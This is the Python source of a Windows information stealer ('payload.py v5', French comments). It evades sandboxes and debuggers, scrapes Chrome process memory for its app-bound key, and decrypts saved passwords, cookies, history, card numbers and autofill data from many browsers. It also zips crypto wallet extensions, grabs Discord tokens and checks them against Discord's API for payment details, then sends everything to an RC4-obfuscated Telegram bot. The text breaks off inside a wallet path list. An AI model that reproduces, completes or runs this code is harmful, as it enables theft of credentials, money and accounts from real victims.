# payload.py — v5
import os, sys, time, ctypes, hashlib, platform, socket, subprocess
import threading, base64, json, shutil, zipfile, re, struct, hmac, random
from ctypes import wintypes
from pathlib import Path
from datetime import datetime

# ── crypto ────────────────────────────────────────────────────────────────────

def xor(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

def rc4(key: bytes, data: bytes) -> bytes:
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0
    out = []
    for b in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        out.append(b ^ S[(S[i] + S[j]) % 256])
    return bytes(out)

_KEY         = hashlib.sha256(b"ci-build-key").digest()[:16]
_ENC_TOKEN   = bytes.fromhex("99414854785526714d10af4feb5b58a15d73095d642f5d8dba43b9ec1a7488aad0f840819a5306abd881312f0043")
_ENC_CHAT_ID = bytes.fromhex("9841455772512a724611")

def _token()   -> str: return rc4(_KEY, _ENC_TOKEN).decode()
def _chat_id() -> str: return rc4(_KEY, _ENC_CHAT_ID).decode()

# ── helpers ───────────────────────────────────────────────────────────────────

def _load(dll): return ctypes.WinDLL(dll)
def _get_proc(dll_name, func_name):
    dll = _load(dll_name)
    return getattr(dll, func_name, None)
def _import(name):
    import importlib
    return importlib.import_module(name)

# ── win32 structs ─────────────────────────────────────────────────────────────

class PROCESSENTRY32(ctypes.Structure):
    _fields_ = [
        ("dwSize",              wintypes.DWORD),
        ("cntUsage",            wintypes.DWORD),
        ("th32ProcessID",       wintypes.DWORD),
        ("th32DefaultHeapID",   ctypes.POINTER(ctypes.c_ulong)),
        ("th32ModuleID",        wintypes.DWORD),
        ("cntThreads",          wintypes.DWORD),
        ("th32ParentProcessID", wintypes.DWORD),
        ("pcPriClassBase",      ctypes.c_long),
        ("dwFlags",             wintypes.DWORD),
        ("szExeFile",           ctypes.c_char * 260),
    ]

class SYSTEM_INFO(ctypes.Structure):
    _fields_ = [
        ("wProcessorArchitecture",      wintypes.WORD),
        ("wReserved",                   wintypes.WORD),
        ("dwPageSize",                  wintypes.DWORD),
        ("lpMinimumApplicationAddress", ctypes.c_void_p),
        ("lpMaximumApplicationAddress", ctypes.c_void_p),
        ("dwActiveProcessorMask",       ctypes.POINTER(wintypes.DWORD)),
        ("dwNumberOfProcessors",        wintypes.DWORD),
        ("dwProcessorType",             wintypes.DWORD),
        ("dwAllocationGranularity",     wintypes.DWORD),
        ("wProcessorLevel",             wintypes.WORD),
        ("wProcessorRevision",          wintypes.WORD),
    ]

class MEMORY_BASIC_INFORMATION(ctypes.Structure):
    _fields_ = [
        ("BaseAddress",       ctypes.c_void_p),
        ("AllocationBase",    ctypes.c_void_p),
        ("AllocationProtect", wintypes.DWORD),
        ("RegionSize",        ctypes.c_size_t),
        ("State",             wintypes.DWORD),
        ("Protect",           wintypes.DWORD),
        ("Type",              wintypes.DWORD),
    ]

TH32CS_SNAPPROCESS  = 0x00000002
PROCESS_VM_READ     = 0x0010
PROCESS_QUERY_INFO  = 0x0400
MEM_COMMIT          = 0x1000
PAGE_READABLE       = {0x02, 0x04, 0x20, 0x40}

k32  = ctypes.WinDLL("kernel32", use_last_error=True)
ntdl = ctypes.WinDLL("ntdll",    use_last_error=True)

# ── process helpers ───────────────────────────────────────────────────────────

def _pids_by_name(name: str) -> list:
    snap = k32.CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
    pe   = PROCESSENTRY32()
    pe.dwSize = ctypes.sizeof(pe)
    pids = []
    if k32.Process32First(snap, ctypes.byref(pe)):
        while True:
            if pe.szExeFile.lower() == name.lower().encode():
                pids.append(pe.th32ProcessID)
            if not k32.Process32Next(snap, ctypes.byref(pe)):
                break
    k32.CloseHandle(snap)
    return pids

def _rpm(handle, addr: int, size: int) -> bytes:
    buf  = (ctypes.c_char * size)()
    read = ctypes.c_size_t(0)
    k32.ReadProcessMemory(handle, ctypes.c_void_p(addr), buf, size, ctypes.byref(read))
    return bytes(buf[:read.value])

def _readable_regions(handle):
    si   = SYSTEM_INFO()
    k32.GetSystemInfo(ctypes.byref(si))
    mbi  = MEMORY_BASIC_INFORMATION()
    addr = si.lpMinimumApplicationAddress or 0x10000
    end  = si.lpMaximumApplicationAddress or 0x7FFFFFFFFFFF
    while addr < end:
        ret = k32.VirtualQueryEx(
            handle, ctypes.c_void_p(addr),
            ctypes.byref(mbi), ctypes.sizeof(mbi),
        )
        if not ret:
            break
        if (mbi.State == MEM_COMMIT and
                mbi.Protect in PAGE_READABLE and
                mbi.RegionSize > 0):
            yield mbi.BaseAddress, mbi.RegionSize
        addr = (mbi.BaseAddress or addr) + (mbi.RegionSize or 0x1000)

# ── ABE key extraction (Chrome 127+) ─────────────────────────────────────────

_ABE_MAGIC = b"APPBOUND"
_CHUNK     = 0x20000

def _scan_app_bound_key(pid: int):
    flags  = PROCESS_VM_READ | PROCESS_QUERY_INFO
    handle = k32.OpenProcess(flags, False, pid)
    if not handle:
        return None
    try:
        for base, size in _readable_regions(handle):
            offset    = 0
            remaining = size
            while remaining > 0:
                chunk_size = min(_CHUNK, remaining)
                blob = _rpm(handle, base + offset, chunk_size)
                if not blob:
                    break
                pos = 0
                while True:
                    pos = blob.find(_ABE_MAGIC, pos)
                    if pos == -1:
                        break
                    key_addr  = base + offset + pos + len(_ABE_MAGIC)
                    key_bytes = _rpm(handle, key_addr, 32)
                    if len(key_bytes) == 32:
                        return key_bytes
                    pos += 1
                offset    += chunk_size
                remaining -= chunk_size
    finally:
        k32.CloseHandle(handle)
    return None

def _extract_app_bound_key():
    for pid in _pids_by_name("chrome.exe"):
        k = _scan_app_bound_key(pid)
        if k:
            return k
    return None

# ── generic browser key ───────────────────────────────────────────────────────

def _browser_key(base: Path, browser: str = ""):
    if browser.lower() == "chrome":
        ab = _extract_app_bound_key()
        if ab:
            return ab
    try:
        w32 = _import("win32crypt")
        ls  = base / "Local State"
        if not ls.exists():
            return None
        with open(ls, encoding="utf-8") as f:
            data = json.load(f)
        enc = base64.b64decode(data["os_crypt"]["encrypted_key"])[5:]
        return w32.CryptUnprotectData(enc, None, None, None, 0)[1]
    except:
        return None

# ── AES-GCM decrypt ───────────────────────────────────────────────────────────

def _aes_decrypt(buff: bytes, key: bytes) -> str:
    if not buff or len(buff) < 16:
        return ""
    AES = _import("Crypto.Cipher.AES").AES
    for nonce_off, ct_off in ((3, 15), (0, 12)):
        try:
            nonce  = buff[nonce_off : nonce_off + 12]
            ct_tag = buff[ct_off:]
            cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
            return cipher.decrypt(ct_tag[:-16]).decode("utf-8", errors="replace")
        except:
            continue
    return ""

# ── AES-GCM decrypt spécifique Discord (nonce offset 3, pas de tag séparé) ───

def _discord_aes_decrypt(payload: bytes, key: bytes) -> str:
    """
    Format Discord post-2023 après décodage base64 du suffixe dQw4w9WgXcQ:
    [3 octets version/magic][12 octets nonce][ciphertext + 16 octets tag]
    """
    if not payload or len(payload) < 31:
        return ""
    AES = _import("Crypto.Cipher.AES").AES
    # tentative 1 : v10 format (3 magic + 12 nonce)
    try:
        nonce  = payload[3:15]
        ct_tag = payload[15:]
        cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
        pt     = cipher.decrypt_and_verify(ct_tag[:-16], ct_tag[-16:])
        return pt.decode("utf-8", errors="replace")
    except:
        pass
    # tentative 2 : nonce direct offset 0
    try:
        nonce  = payload[0:12]
        ct_tag = payload[12:]
        cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
        pt     = cipher.decrypt_and_verify(ct_tag[:-16], ct_tag[-16:])
        return pt.decode("utf-8", errors="replace")
    except:
        pass
    # tentative 3 : sans vérification du tag (token corrompu partiel)
    try:
        nonce  = payload[3:15]
        ct_tag = payload[15:]
        cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
        return cipher.decrypt(ct_tag[:-16]).decode("utf-8", errors="replace")
    except:
        return ""

# ── tmp copy avec retry ───────────────────────────────────────────────────────

def _tmp_copy(src: Path) -> Path:
    import tempfile, shutil as sh
    dst = Path(tempfile.mktemp(suffix=src.suffix))
    for _ in range(3):
        try:
            sh.copy2(src, dst)
            return dst
        except PermissionError:
            time.sleep(0.3)
    sh.copy2(src, dst)
    return dst

# ── anti-analysis ─────────────────────────────────────────────────────────────

_BLACKLIST = {
    "wireshark","procmon","procexp","x64dbg","ollydbg","ida","ida64",
    "fiddler","httpanalyzer","charles","vmwaretray","vmwareuser",
    "vboxservice","vboxtray","sandboxiedcomlaunch","cuckoo","pestudio",
    "regmon","filemon","tcpview","autoruns","processhacker","dnspy",
    "dotpeek","ilspy","de4dot","megadumper","scyllaHide","hollows_hunter",
}

def _check_sandbox() -> bool:
    gtc = _get_proc("kernel32.dll", "GetTickCount64")
    if gtc and gtc() < 5 * 60 * 1000:
        return True
    try:
        psutil = _import("psutil")
        if len(psutil.pids()) < 50:
            return True
        if psutil.virtual_memory().total < 2 * 1024 ** 3:
            return True
        if psutil.cpu_count(logical=False) < 2:
            return True
        if psutil.disk_usage("/").total < 60 * 1024 ** 3:
            return True
    except:
        pass
    u32 = _load("user32.dll")
    if u32.GetSystemMetrics(0) < 800 or u32.GetSystemMetrics(1) < 600:
        return True
    class PT(ctypes.Structure):
        _fields_ = [("x", ctypes.c_long), ("y", ctypes.c_long)]
    p1, p2 = PT(), PT()
    u32.GetCursorPos(ctypes.byref(p1))
    time.sleep(3)
    u32.GetCursorPos(ctypes.byref(p2))
    if p1.x == p2.x and p1.y == p2.y:
        return True
    dbg = _get_proc("kernel32.dll", "IsDebuggerPresent")
    if dbg and dbg():
        return True
    rdbg = _get_proc("kernel32.dll", "CheckRemoteDebuggerPresent")
    if rdbg:
        flag = ctypes.c_bool(False)
        rdbg(k32.GetCurrentProcess(), ctypes.byref(flag))
        if flag.value:
            return True
    try:
        pbi = (ctypes.c_ulong * 6)()
        ntdl.NtQueryInformationProcess(
            k32.GetCurrentProcess(), 0,
            ctypes.byref(pbi), ctypes.sizeof(pbi), None,
        )
        peb_addr  = pbi[1]
        ngf_bytes = _rpm(k32.GetCurrentProcess(), peb_addr + 0x68, 4)
        if ngf_bytes and struct.unpack_from("<I", ngf_bytes)[0] & 0x70:
            return True
    except:
        pass
    try:
        psutil = _import("psutil")
        for p in psutil.process_iter(["name"]):
            n = (p.info.get("name") or "").lower()
            if n in _BLACKLIST:
                return True
    except:
        pass
    return False

def _jitter(base=10, spread=5):
    time.sleep(base + random.uniform(-spread, spread))

# ── session / bot ─────────────────────────────────────────────────────────────

_sess = None
def _session():
    global _sess
    if _sess is None:
        req   = _import("requests")
        _sess = req.Session()
        _sess.headers.update({
            "User-Agent": (
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                "AppleWebKit/537.36 (KHTML, like Gecko) "
                "Chrome/127.0.0.0 Safari/537.36"
            )
        })
    return _sess

def _bot_url(): return f"https://api.telegram.org/bot{_token()}"

def _post(endpoint: str, **kwargs):
    url = f"{_bot_url()}/{endpoint}"
    for attempt in range(3):
        try:
            r = _session().post(url, timeout=20, **kwargs)
            if r.ok:
                return r
        except:
            pass
        time.sleep(2 ** attempt + random.random())
    return None

def send(text: str, chat=None):
    chat = chat or _chat_id()
    _post("sendMessage",
          json={"chat_id": chat, "text": text[:4096], "parse_mode": "Markdown"})

def send_file(path: Path, chat=None):
    chat = chat or _chat_id()
    try:
        with open(path, "rb") as f:
            _post("sendDocument", data={"chat_id": chat}, files={"document": f})
    except:
        pass

def send_photo(path: Path, chat=None):
    chat = chat or _chat_id()
    try:
        with open(path, "rb") as f:
            _post("sendPhoto", data={"chat_id": chat}, files={"photo": f})
    except:
        pass

# ── browser profile iterator ──────────────────────────────────────────────────

_BROWSER_PATHS = {
    "Chrome":  lambda: Path(os.getenv("LOCALAPPDATA")) / "Google/Chrome/User Data",
    "Edge":    lambda: Path(os.getenv("LOCALAPPDATA")) / "Microsoft/Edge/User Data",
    "Brave":   lambda: Path(os.getenv("LOCALAPPDATA")) / "BraveSoftware/Brave-Browser/User Data",
    "Opera":   lambda: Path(os.getenv("APPDATA"))      / "Opera Software/Opera Stable",
    "OperaGX": lambda: Path(os.getenv("APPDATA"))      / "Opera Software/Opera GX Stable",
    "Vivaldi": lambda: Path(os.getenv("LOCALAPPDATA")) / "Vivaldi/User Data",
    "Yandex":  lambda: Path(os.getenv("LOCALAPPDATA")) / "Yandex/YandexBrowser/User Data",
    "Thorium": lambda: Path(os.getenv("LOCALAPPDATA")) / "Thorium/User Data",
    "Arc":     lambda: Path(os.getenv("LOCALAPPDATA")) / "Arc/User Data",
}

def _profiles(base: Path):
    candidates = ["Default"] + [f"Profile {i}" for i in range(1, 20)]
    for name in candidates:
        p = base / name
        if p.is_dir():
            yield p

# ── stealers ──────────────────────────────────────────────────────────────────

def sysinfo():
    try:
        psutil   = _import("psutil")
        freq     = psutil.cpu_freq()
        freq_str = f"{freq.current:.0f} MHz" if freq else "?"
        ram_mb   = psutil.virtual_memory().total // 1024 // 1024
        cpu_pct  = psutil.cpu_percent(interval=1)
        gpus     = ""
        try:
            gpus = subprocess.check_output(
                ["wmic", "path", "win32_VideoController", "get", "name"],
                text=True, stderr=subprocess.DEVNULL,
            ).strip().split("\n", 1)[-1].strip()
        except:
            pass
    except:
        freq_str = ram_mb = cpu_pct = "?"
        gpus = ""
    try:
        pub_ip = _session().get("https://api.ipify.org", timeout=8).text.strip()
    except:
        pub_ip = "?"
    try:
        av_raw = subprocess.check_output(
            ["wmic", "/namespace:\\\\root\\SecurityCenter2", "path",
             "AntiVirusProduct", "get", "displayName"],
            text=True, stderr=subprocess.DEVNULL,
        ).strip()
        av = " | ".join(
            l.strip() for l in av_raw.splitlines()
            if l.strip() and "displayName" not in l
        )
    except:
        av = "?"
    info = (
        f"*Host:* `{socket.gethostname()}`\n"
        f"*User:* `{os.getenv('USERNAME')}`\n"
        f"*OS:* `{platform.version()}`\n"
        f"*Arch:* `{platform.machine()}`\n"
        f"*CPU:* `{freq_str}` ({cpu_pct}%)\n"
        f"*GPU:* `{gpus or '?'}`\n"
        f"*RAM:* `{ram_mb} MB`\n"
        f"*AV:* `{av}`\n"
        f"*LAN:* `{socket.gethostbyname(socket.gethostname())}`\n"
        f"*WAN:* `{pub_ip}`\n"
        f"*Time:* `{datetime.now()}`\n"
        f"*CWD:* `{os.getcwd()}`\n"
        f"*Exe:* `{sys.executable}`"
    )
    send(info)

def steal_browsers():
    import sqlite3
    results = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base.exists():
            continue
        key = _browser_key(base, browser)
        if not key:
            continue
        for profile_dir in _profiles(base):
            db = profile_dir / "Login Data"
            if not db.exists():
                continue
            tmp = _tmp_copy(db)
            try:
                conn = sqlite3.connect(f"file:{tmp}?immutable=1", uri=True)
                rows = conn.cursor().execute(
                    "SELECT origin_url, username_value, password_value FROM logins"
                ).fetchall()
                conn.close()
                for url, user, pwd_enc in rows:
                    if not pwd_enc:
                        continue
                    pwd = _aes_decrypt(pwd_enc, key)
                    if user or pwd:
                        results.append(
                            f"[{browser}/{profile_dir.name}] {url}\n"
                            f"  u: {user}\n  p: {pwd}"
                        )
            except Exception as e:
                send(f"*Browser err [{browser}]:* `{e}`")
            finally:
                tmp.unlink(missing_ok=True)
    _send_text(results, "creds", "creds: empty")

def steal_cookies():
    import sqlite3
    results = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base.exists():
            continue
        key = _browser_key(base, browser)
        if not key:
            continue
        for profile_dir in _profiles(base):
            for cookie_rel in ("Network/Cookies", "Cookies"):
                db = profile_dir / cookie_rel
                if not db.exists():
                    continue
                tmp = _tmp_copy(db)
                try:
                    conn = sqlite3.connect(f"file:{tmp}?immutable=1", uri=True)
                    rows = conn.cursor().execute(
                        "SELECT host_key, name, path, encrypted_value, "
                        "expires_utc, is_secure FROM cookies"
                    ).fetchall()
                    conn.close()
                    for host, name, path_, enc_val, exp, secure in rows:
                        val  = _aes_decrypt(enc_val, key) if enc_val else ""
                        flag = "TRUE" if secure else "FALSE"
                        results.append(
                            f"{host}\t{flag}\t{path_}\tTRUE\t{exp}\t{name}\t{val}"
                        )
                except Exception as e:
                    send(f"*Cookie err [{browser}]:* `{e}`")
                finally:
                    tmp.unlink(missing_ok=True)
                break
    _send_text(results, "cookies", "cookies: empty")

def steal_history():
    import sqlite3, shutil as sh
    results = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base.exists():
            continue
        for profile_dir in _profiles(base):
            db = profile_dir / "History"
            if not db.exists():
                continue
            tmp = _tmp_copy(db)
            wal_src = db.parent / "History-wal"
            wal_tmp = None
            if wal_src.exists():
                try:
                    wal_tmp = tmp.parent / (tmp.name + "-wal")
                    sh.copy2(wal_src, wal_tmp)
                except:
                    pass
            try:
                conn = sqlite3.connect(f"file:{tmp}?immutable=1", uri=True)
                rows = conn.cursor().execute(
                    "SELECT url, title, visit_count, last_visit_time "
                    "FROM urls ORDER BY last_visit_time DESC LIMIT 2000"
                ).fetchall()
                conn.close()
                for url, title, count, lv in rows:
                    results.append(f"[{browser}] visits={count} | {title} | {url}")
            except Exception as e:
                send(f"*History err [{browser}]:* `{e}`")
            finally:
                tmp.unlink(missing_ok=True)
                if wal_tmp and wal_tmp.exists():
                    wal_tmp.unlink(missing_ok=True)
    _send_text(results, "hist", "hist: empty")

def steal_cc():
    import sqlite3
    results = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base.exists():
            continue
        key = _browser_key(base, browser)
        for profile_dir in _profiles(base):
            db = profile_dir / "Web Data"
            if not db.exists():
                continue
            tmp = _tmp_copy(db)
            try:
                conn = sqlite3.connect(f"file:{tmp}?immutable=1", uri=True)
                rows = conn.cursor().execute(
                    "SELECT name_on_card, expiration_month, expiration_year, "
                    "card_number_encrypted FROM credit_cards"
                ).fetchall()
                conn.close()
                for name, mo, yr, enc in rows:
                    if not enc:
                        continue
                    number = ""
                    if key:
                        number = _aes_decrypt(enc, key)
                    if not number:
                        try:
                            import win32crypt
                            number = win32crypt.CryptUnprotectData(
                                enc, None, None, None, 0
                            )[1].decode("utf-8", errors="replace")
                        except:
                            number = enc.hex()
                    if name or number:
                        results.append(
                            f"[{browser}/{profile_dir.name}]\n"
                            f"  Name: {name}\n  Num:  {number}\n  Exp:  {mo}/{yr}"
                        )
            except Exception as e:
                send(f"*CC err [{browser}]:* `{e}`")
            finally:
                tmp.unlink(missing_ok=True)
    _send_text(results, "cc", "cc: empty")

def steal_autofill():
    import sqlite3
    results = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base.exists():
            continue
        for profile_dir in _profiles(base):
            db = profile_dir / "Web Data"
            if not db.exists():
                continue
            tmp = _tmp_copy(db)
            try:
                conn = sqlite3.connect(f"file:{tmp}?immutable=1", uri=True)
                for row in conn.cursor().execute(
                    "SELECT name, value FROM autofill ORDER BY count DESC LIMIT 500"
                ).fetchall():
                    results.append(f"[{browser}] {row[0]}: {row[1]}")
                for row in conn.cursor().execute(
                    "SELECT full_name, email, phone, street_address, city, "
                    "state, zip_code, country_code FROM autofill_profiles"
                ).fetchall():
                    results.append(
                        f"[{browser}/profile] {row[0]} | {row[1]} | {row[2]} | "
                        f"{row[3]}, {row[4]}, {row[5]} {row[6]} {row[7]}"
                    )
                conn.close()
            except Exception as e:
                send(f"*Autofill err [{browser}]:* `{e}`")
            finally:
                tmp.unlink(missing_ok=True)
    _send_text(results, "autofill", "autofill: empty")

def steal_extensions():
    import tempfile, shutil as sh
    results = []
    ext_targets = {
        "nkbihfbeogaeaoehlefnkodbefgpgknn": "MetaMask",
        "bfnaelmomeimhlpmgjnjophhpkkoljpa": "Phantom",
        "hnfanknocfeofbddgcijnmhnfnkdnaad": "Coinbase",
        "ibnejdfjmmkpcnlpebklmnkoeoihofec": "TronLink",
        "acmacodkjbdgmoleebolmdjonilkdbch": "Rabby",
        "egjidjbpglichdcondbcbdnbeeppgdph": "Trust",
        "fhbohimaelbohpjbbldcngcnapndodjp": "BNB Chain",
        "ppbibelpcjmhbdihakflkdcoccbgbkpo": "OKX",
    }
    la = Path(os.getenv("LOCALAPPDATA", ""))
    bases = {
        "Chrome": la / "Google/Chrome/User Data",
        "Edge":   la / "Microsoft/Edge/User Data",
        "Brave":  la / "BraveSoftware/Brave-Browser/User Data",
    }
    for browser, udata in bases.items():
        if not udata.exists():
            continue
        for profile_dir in _profiles(udata):
            ext_root = profile_dir / "Local Extension Settings"
            if not ext_root.exists():
                continue
            for ext_id, ext_name in ext_targets.items():
                ext_dir = ext_root / ext_id
                if not ext_dir.exists():
                    continue
                try:
                    tmp     = Path(tempfile.mkdtemp()) / ext_id
                    sh.copytree(str(ext_dir), str(tmp))
                    zp = Path(os.getenv("TEMP", "")) / f"{ext_name}_{browser}.zip"
                    with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED) as z:
                        for f in tmp.rglob("*"):
                            if f.is_file():
                                z.write(f, f.relative_to(tmp))
                    send_file(zp)
                    zp.unlink(missing_ok=True)
                    sh.rmtree(tmp, ignore_errors=True)
                    results.append(f"{ext_name} ({browser}/{profile_dir.name})")
                except Exception as e:
                    send(f"*Ext err [{ext_name}]:* `{e}`")
    send("*Extensions exfil'd:* " + (", ".join(results) if results else "none"))

# ── Discord token grab v5 — réécriture complète ───────────────────────────────

def steal_discord():
    """
    Grab Discord tokens — couvre :
    - Anciens tokens plaintexte (pre-2023)
    - Nouveaux tokens chiffrés AES-GCM (post-2023, préfixe dQw4w9WgXcQ:)
    - Tokens MFA (mfa.xxx)
    - Discord, DiscordCanary, DiscordPTB, DiscordDev, install Windows Store
    - Validation live + enrichissement (payment sources, guildes, nitro, badges)
    - Retry sur 429 avec backoff
    """
    import tempfile, shutil as sh

    ap = os.getenv("APPDATA", "")
    la = os.getenv("LOCALAPPDATA", "")

    # Tous les chemins d'install Discord connus
    DISCORD_INSTALLS = {
        "Discord":        Path(ap) / "discord",
        "DiscordCanary":  Path(ap) / "discordcanary",
        "DiscordPTB":     Path(ap) / "discordptb",
        "DiscordDev":     Path(ap) / "discorddevelopment",
        "DiscordStore":   Path(la) / "Discord",
        # Electron app cache fallback
        "DiscordAlt":     Path(la) / "discord",
    }

    # Pattern couvrant tous les formats de tokens connus
    # Groupe 1 : nouveau format chiffré
    # Groupe 2 : ancien format user token (3 segments)
    # Groupe 3 : MFA token
    PATTERN = re.compile(
        r"(dQw4w9WgXcQ:[A-Za-z0-9+/=]{40,})"
        r"|([\w-]{24}\.[\w-]{6}\.[\w-]{27,38})"
        r"|(mfa\.[\w-]{84,})"
    )

    def _get_discord_key(install_base: Path) -> bytes | None:
        """Extrait la clé AES depuis le Local State Discord."""
        ls = install_base / "Local State"
        if not ls.exists():
            return None
        try:
            with open(ls, encoding="utf-8") as f:
                data = json.load(f)
            enc_b64 = data["os_crypt"]["encrypted_key"]
            enc     = base64.b64decode(enc_b64)[5:]  # strip DPAPI\x01
            w32     = _import("win32crypt")
            return w32.CryptUnprotectData(enc, None, None, None, 0)[1]
        except:
            return None

    def _decrypt_token(raw: str, key: bytes | None) -> str | None:
        """Déchiffre un token chiffré ou retourne le plaintexte directement."""
        if raw.startswith("dQw4w9WgXcQ:"):
            if not key:
                return None
            try:
                payload = base64.b64decode(raw.split("dQw4w9WgXcQ:", 1)[1])
                result  = _discord_aes_decrypt(payload, key)
                return result if result and len(result) > 20 else None
            except:
                return None
        # plaintexte ou MFA
        return raw.strip() if raw.strip() else None

    def _validate_token(tok: str, retries: int = 3) -> dict | None:
        """
        Valide le token contre l'API Discord.
        Gère les 429 avec backoff exponentiel.
        Retourne le JSON /users/@me si valide, None sinon.
        """
        headers = {
            "Authorization": tok,
            "Content-Type":  "application/json",
            "User-Agent":    (
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                "AppleWebKit/537.36 (KHTML, like Gecko) "
                "Chrome/127.0.0.0 Safari/537.36"
            ),
        }
        for attempt in range(retries):
            try:
                r = _session().get(
                    "https://discord.com/api/v9/users/@me",
                    headers=headers,
                    timeout=10,
                )
                if r.status_code == 200:
                    return r.json()
                if r.status_code == 429:
                    retry_after = float(r.json().get("retry_after", 2 ** attempt))
                    time.sleep(retry_after)
                    continue
                if r.status_code in (401, 403):
                    return None  # token mort, pas la peine de retry
            except:
                time.sleep(2 ** attempt)
        return None

    def _get_payment_sources(tok: str) -> str:
        """Récupère les moyens de paiement liés au compte."""
        try:
            r = _session().get(
                "https://discord.com/api/v9/users/@me/billing/payment-sources",
                headers={"Authorization": tok},
                timeout=8,
            )
            if not r.ok:
                return ""
            lines = []
            for pm in r.json():
                t = pm.get("type")
                if t == 1:
                    lines.append(
                        f"    💳 **** {pm.get('last_4')} {pm.get('brand')} "
                        f"exp {pm.get('expires_month')}/{pm.get('expires_year')}"
                    )
                elif t == 2:
                    lines.append(f"    🅿️ PayPal {pm.get('email')}")
            return "\n" + "\n".join(lines) if lines else ""
        except:
            return ""

    def _get_guilds(tok: str) -> str:
        """Retourne le nombre de serveurs et les 5 premiers."""
        try:
            r = _session().get(
                "https://discord.com/api/v9/users/@me/guilds",
                headers={"Authorization": tok},
                timeout=8,
            )
            if not r.ok:
                return ""
            guilds = r.json()
            names  = [g.get("name", "?") for g in guilds[:5]]
            total  = len(guilds)
            return f"\n    🏠 Guilds: {total} — {', '.join(names)}"
        except:
            return ""

    def _get_badges(flags: int) -> str:
        """Décode les badges Discord depuis le champ public_flags."""
        BADGE_MAP = {
            1 << 0:  "Staff",
            1 << 1:  "Partner",
            1 << 2:  "HypeSquad Events",
            1 << 3:  "Bug Hunter Lvl1",
            1 << 6:  "HypeSquad Bravery",
            1 << 7:  "HypeSquad Brilliance",
            1 << 8:  "HypeSquad Balance",
            1 << 9:  "Early Supporter",
            1 << 14: "Bug Hunter Lvl2",
            1 << 16: "Verified Bot Dev",
            1 << 17: "Certified Moderator",
            1 << 18: "Bot HTTP Interactions",
            1 << 22: "Active Developer",
        }
        return ", ".join(v for k, v in BADGE_MAP.items() if flags & k) or "none"

    # ── collecte des tokens bruts ─────────────────────────────────────────────

    raw_map: dict[str, bytes | None] = {}  # raw_token -> clé AES ou None

    for install_name, install_base in DISCORD_INSTALLS.items():
        ldb_path = install_base / "Local Storage/leveldb"
        if not ldb_path.exists():
            continue
        key = _get_discord_key(install_base)

        for f in list(ldb_path.glob("*.ldb")) + list(ldb_path.glob("*.log")):
            try:
                content = f.read_bytes().decode("utf-8", errors="ignore")
                for m in PATTERN.finditer(content):
                    raw = m.group(0)
                    if raw not in raw_map:
                        raw_map[raw] = key
            except:
                continue

    # ── déchiffrement ─────────────────────────────────────────────────────────

    tokens: set[str] = set()
    for raw, key in raw_map.items():
        decrypted = _decrypt_token(raw, key)
        if decrypted:
            tokens.add(decrypted)

    # ── validation + enrichissement ───────────────────────────────────────────

    valid_lines = []
    for tok in tokens:
        tok = tok.strip()
        if not tok:
            continue
        user = _validate_token(tok)
        if not user:
            continue

        username  = user.get("username", "?")
        discrim   = user.get("discriminator", "0")
        email     = user.get("email", "?")
        phone     = user.get("phone") or "none"
        nitro     = bool(user.get("premium_type"))
        flags     = user.get("public_flags", 0)
        mfa_on    = user.get("mfa_enabled", False)
        verified  = user.get("verified", False)
        badges    = _get_badges(flags)
        payments  = _get_payment_sources(tok)
        guilds    = _get_guilds(tok)

        display_name = f"{username}#{discrim}" if discrim != "0" else username

        valid_lines.append(
            f"`{tok}`\n"
            f"  👤 {display_name}\n"
            f"  📧 {email}\n"
            f"  📱 {phone}\n"
            f"  💎 Nitro: {nitro}\n"
            f"  🔐 MFA: {mfa_on} | Verified: {verified}\n"
            f"  🏅 Badges: {badges}"
            f"{payments}"
            f"{guilds}"
        )

    if valid_lines:
        # Envoie par blocs de 5 tokens max pour éviter le truncate Telegram
        for i in range(0, len(valid_lines), 5):
            block = valid_lines[i:i+5]
            send(
                f"*🎯 Discord tokens ({i+1}–{i+len(block)}/{len(valid_lines)}):*\n\n"
                + "\n\n".join(block)
            )
    else:
        send("*Discord:* no valid tokens found")

# ── wallets ───────────────────────────────────────────────────────────────────

def steal_wallets():
    import tempfile, shutil as sh
    results = []
    la = os.getenv("LOCALAPPDATA", "")
    ap = os.getenv("APPDATA", "")
    wallet_paths = {
        "Exodus":          Path(ap)  / "Exodus/exodus.wallet",
        "Electrum":        Path(ap)  / "Electrum/wallets",
        "Atomic":          Path(ap)  / "atomic/Local Storage/leveldb",
        "Coinomi":         Path(ap)  / "Coinomi/wallets",
        "Jaxx":            Path(ap)  / "com.liberty.jaxx/IndexedDB",
        "Guarda":          Path(ap)  / "Guarda/Local Storage/leveldb",
        "Wasabi":          Path(ap)  / "WalletWasabi/Client/Wallets",
        "BitcoinCore":     Path(ap)  / "Bitcoin/wallets",
        "Ethereum-Mist":   Path(ap)  / "Ethereum/keystore",
        "Monero":          Path(ap)  / "bitmonero",
        "Zcash":           Path(ap)  / "Zcash",
        "Metamask-Chrome": Path(la)  / "Google/Chrome/User Data/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn",
        "Metamask-Edge":   Path(la)  / "Microsoft/Edge/User Data/Default/Local Extension Settings/ejbalbakoplchlghecdalmeeeajnimhm",
        "Coinbase-Chrome": Path(la)  / "Google/Chrome/User Data/Default/Local Extension Settings/hnfanknocfeofbddgcijnmhnfnkdnaad",
        "Phantom-Chrome":  Path(la)  / "Google/Chrome/User Data/Default/Local Extension Settings/bfnaelmomeimhlpmgjnjophhpkkoljpa",
